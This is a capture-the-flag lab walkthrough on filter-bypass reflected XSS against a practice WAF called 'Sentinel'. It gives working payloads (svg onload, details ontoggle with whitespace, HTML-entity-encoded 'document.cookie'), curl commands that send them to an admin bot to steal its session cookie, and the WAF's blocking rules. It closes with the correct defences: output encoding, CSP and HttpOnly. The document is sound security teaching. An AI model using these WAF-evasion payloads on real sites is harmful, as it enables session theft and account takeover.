# Lab 09 — Filter-Bypass XSS ("Sentinel") — Full Walkthrough

> **Flag:** `FLAG{filter_bypass_pwned}` (your live instance uses a per-instance random flag — the value you steal from the admin's cookie is the one you submit).

---

## 1. The concept (in plain words)

You already know **reflected XSS** (Lab 06): the server takes something from your request and
pastes it straight into a page, so if you send HTML it runs in the victim's browser.

Real apps rarely leave that wide open. Instead they bolt on a **WAF** (Web Application
Firewall) or a homegrown "input filter": a list of bad patterns (`<script>`, `onerror=`, …).
If your request matches, it gets **blocked** before it ever reaches the page.

This lab is not about *finding* the sink — the reflection is obvious and every tier reflects
raw HTML. It is about **beating the filter**. That's the daily reality of offensive XSS work:
the bug is there, but a blacklist stands between you and execution, and blacklists are almost
always incomplete. Each tier hands you a stricter filter and forces a cleverer **encoding /
obfuscation** trick.

**Analogy:** the WAF is a bouncer with a printed list of banned names. He's not checking IDs —
he's pattern-matching the *spelling* on your shirt. Wear a shirt that says the same thing a
different way (a synonym, a space in the middle, a letter written as its HTML entity) and he
waves you through, because his list didn't have *that* spelling.

The **flag** is a support-admin's session cookie. You can't just `alert()` yourself — you have
to make the admin's browser run your code and **send the cookie to you**.

---

## 2. The key technique

An XSS payload has to survive **two** different readers:

1. **The WAF** — reads the **raw bytes** of your request and matches regexes.
2. **The browser** — reads the **reflected HTML**, and *normalises* it: it decodes HTML
   entities, tolerates weird whitespace, is case-insensitive about tags/attributes, and will
   happily run event handlers.

Every bypass in this lab exploits a **gap between what the WAF sees and what the browser
does**:

| Gap | Trick |
|-----|-------|
| WAF blacklists one tag | Use a *different* tag/vector |
| WAF's handler regex needs `on…=` with no space | Put a **space** before `=` (browser still runs it) |
| WAF matches raw bytes, never HTML-decodes; browsers decode entities in attribute **values** | Hide a blocked **keyword** in the value as HTML entities (`docum&#101;nt` → `document`) |

---

## 3. Setup — what you're working with

- **The sink:** `GET /s?q=<term>` reflects `<term>` into the results page (raw on the scored
  tiers). Open `http://<your-lab-url>/s?q=<b>hi</b>` and **View Source** — on `low` you'll see
  your `<b>` rendered as bold, proof it's live HTML.
- **The WAF:** if your query matches a rule, you get a **"🛡 Request blocked by Sentinel WAF"**
  page instead. That's how you know a rule caught you.
- **The bot:** the Sentinel SPA has a **Report to Admin** tab (`POST /api/report`). A headless
  support admin (a real DOM, carrying a `flag=FLAG{…}` cookie) opens the link you report.
- **Your listener:** `GET /collect?c=…` records anything sent to it; the **Threat Monitor** tab
  polls it and surfaces the captured flag.

**The exfiltration primitive.** The admin runs a **real browser**, so a `fetch`, an `<img>`
beacon, or **XMLHttpRequest** all work — placed inside an **auto-firing event handler**. We
use `XMLHttpRequest`:

```js
var x=new XMLHttpRequest();
x.open('GET','/collect?c='+encodeURIComponent(document.cookie));
x.send();
```

Everywhere below, `PAYLOAD` = that one-liner.

---

## 4. Low — the WAF only knows `<script>`

**The filter:** blocks the literal keyword `<script` (case-insensitive). Nothing else.

**The idea:** a blacklist that hard-codes one tag misses every other vector. You don't need
`<script>` at all — use an element with a handler that fires on its own. `<svg onload>` is the
classic. (Note: even without the WAF, the bot won't auto-run a *bare* injected `<script>`, so an
auto-firing handler is the right tool anyway.)

**Browser way**

1. Go to **Help Center**, and as your search term paste:
   ```html
   <svg onload="var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()"></svg>
   ```
2. Click **Open results ↗** — the page reflects it and (in your own browser) it runs. No block
   page = the WAF let it through.
3. Click **Report this result to an admin →**, then **Send to admin**.
4. Open **Threat Monitor** — the admin's `flag=FLAG{…}` cookie appears. Copy the flag.

**Terminal way**

```bash
LAB=http://<your-lab-url>
PAYLOAD='<svg onload="var x=new XMLHttpRequest();x.open(\047GET\047,\047/collect?c=\047+encodeURIComponent(document.cookie));x.send()"></svg>'
Q=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))' "$PAYLOAD")
curl -s -X POST "$LAB/api/report" -H 'content-type: application/json' --data "{\"url\":\"/s?q=$Q\"}"
curl -s "$LAB/api/collected"      # → the flag
```

**What just happened:** the WAF's rule was `/<script/i`. `<svg onload>` contains no "script"
substring, so it passed untouched and executed in the admin's DOM.

**Lesson:** blacklisting a keyword blocks *that keyword*, not the *attack class*. There are
dozens of tags with auto-firing handlers.

---

## 5. Medium — tags and handlers, but a whitespace blind spot

**The filter:** now blocks `<script>`, `<svg>`, `<img>`, `javascript:`, **and** the pattern
`on\w+=` (an event handler glued directly to `=`).

**The idea:** the handler regex demands `on…` immediately followed by `=`. But HTML lets you put
**whitespace around the `=`** in an attribute — `ontoggle =` is perfectly valid markup, and it
does **not** match `on\w+=`. Switch to a tag the WAF didn't list (`<details>`), whose `ontoggle`
handler fires when it opens:

```html
<details open ontoggle ="PAYLOAD"></details>
```

Note the **space before `=`**. (`<svg>` is now blocked, so we leave it behind.)

**Browser way:** same flow as §4 — paste it as the search term, confirm no block page, **Report
to Admin**, read **Threat Monitor**.

**Terminal way:** identical to §4 with

```bash
PAYLOAD='<details open ontoggle ="var x=new XMLHttpRequest();x.open(\047GET\047,\047/collect?c=\047+encodeURIComponent(document.cookie));x.send()"></details>'
```

**What just happened:** the WAF saw `ontoggle =` (space before `=`), which its `on\w+=` rule
can't match, so it passed. The browser parses `ontoggle` as an event-handler attribute anyway
and fires it when `<details open>` toggles open.

**Lesson:** regexes encode a *human's mental model* of the syntax. The real HTML grammar is far
more permissive (whitespace, slashes, quoting), and each gap is a bypass.

---

## 6. High — a cookie-theft rule, so encode the keywords

**The filter:** the handler gap from medium is *still open* (`on\w+=` with no space), but
Sentinel adds a **data-loss rule**: it blocks any request that mentions **`document`** or
**`cookie`** (case-insensitive) — an attempt to stop cookie theft outright. Your medium payload
now trips it, because it literally contains `document.cookie`.

**The idea:** the WAF scans the **raw request bytes** and never HTML-decodes — but a browser
**does** decode HTML entities inside an **attribute value** before it runs the handler. So keep
the space-before-`=` handler *and* spell the blocked keywords with entities in the value.
`&#101;` is the entity for `e`:

```html
<details open ontoggle ="…encodeURIComponent(docum&#101;nt.cooki&#101;)…"></details>
```

- The **WAF** sees `ontoggle =` (space → not `on\w+=`) and the strings `docum&#101;nt` /
  `cooki&#101;` — neither contains the substring `document` or `cookie`, so **no rule matches**.
- The **browser** decodes the entities *inside the attribute value* → `document.cookie`, and the
  `ontoggle` handler fires. Cookie stolen.

That's **two encodings stacked**: whitespace to dodge the handler regex, HTML entities to dodge
the content rule.

**Browser way:** paste this as your search term, confirm it isn't blocked, **Report to Admin**,
read **Threat Monitor**:

```html
<details open ontoggle ="var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(docum&#101;nt.cooki&#101;));x.send()"></details>
```

**Terminal way:** same `POST /api/report` flow as §4, with

```bash
PAYLOAD='<details open ontoggle ="var x=new XMLHttpRequest();x.open(\047GET\047,\047/collect?c=\047+encodeURIComponent(docum&#101;nt.cooki&#101;));x.send()"></details>'
```

**What just happened:** you exploited a **normalisation mismatch**. The WAF and the browser
disagree about what the bytes *mean* — the WAF reads them literally, the browser decodes entities
in the value — and you live in the disagreement. (Real WAFs try to close this by decoding before
matching, which is why the next tier, the real fix, doesn't rely on a WAF at all.)

**Lesson:** a filter that inspects a *different representation* of the input than the sink
consumes is always bypassable. This is the heart of "filter-bypass" XSS: URL-encoding,
double-encoding, HTML entities, unicode, mixed case, comments inside tags — all ways to say the
same thing in a spelling the filter didn't anticipate.

---

## 7. Impossible — the real fix (no bypass)

**The build:** the reflection is **HTML-entity-encoded on output** (contextual output
encoding): `<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`, `&` → `&amp;`. Plus a strict
**Content-Security-Policy** and an **HttpOnly** flag cookie.

Try any payload from §4–§6. On the results page your input now appears as **literal text** —
`<details …>` shows up as the characters `<details …>`, not an element. Nothing parses as
markup, so nothing executes. Even if a sink were missed, the **CSP** forbids inline/injected
script and off-origin beacons, and **HttpOnly** hides the cookie from `document.cookie`.

**Why this is the actual fix:** notice we **deleted the WAF from the equation**. The correct
defense isn't a smarter blacklist — it's **encoding untrusted data for the exact context it
lands in** (here, HTML text). Do that and there is no payload to bypass, because your input can
never *become* markup in the first place. The WAF is at best defense-in-depth; output encoding is
the control that actually works.

**Takeaways:**
- **Encode on output, per context** (HTML body, HTML attribute, JS string, URL, CSS each differ).
- **Prefer safe sinks / auto-escaping templates** (React `{value}`, `textContent`) over building
  HTML from strings.
- Treat WAFs/blacklists as **speed bumps, not fixes**. If your security depends on one, assume it
  can be bypassed.

---

## 8. Glossary

- **WAF (Web Application Firewall):** a filter in front of an app that blocks requests matching
  known-bad patterns. Pattern-based → bypassable.
- **Blacklist / denylist:** "block these specific bad things." Fails open on anything not listed.
- **Reflected XSS:** the server echoes request input into a response; injected HTML runs in the
  victim's browser.
- **Event handler attribute:** `onload`, `onerror`, `ontoggle`, … — JS that runs when a DOM event
  fires. A no-`<script>` way to execute code.
- **HTML entity:** an encoded character like `&#101;` (`e`) or `&lt;` (`<`). Browsers decode them
  while parsing; naive filters often don't.
- **Normalisation mismatch:** the filter and the sink interpret the same bytes differently (case,
  whitespace, encoding). The classic root cause of filter-bypass bugs.
- **Contextual output encoding:** encoding untrusted data for the precise place it's inserted.
  The real fix for XSS.
- **CSP (Content-Security-Policy):** an HTTP header restricting what scripts/resources a page may
  run/load — defense-in-depth against XSS.
- **HttpOnly cookie:** a cookie JavaScript can't read (`document.cookie` won't show it), so XSS
  can't steal it directly.
- **Exfiltration:** sending stolen data (here, the cookie) to an attacker-controlled endpoint
  (`/collect`).
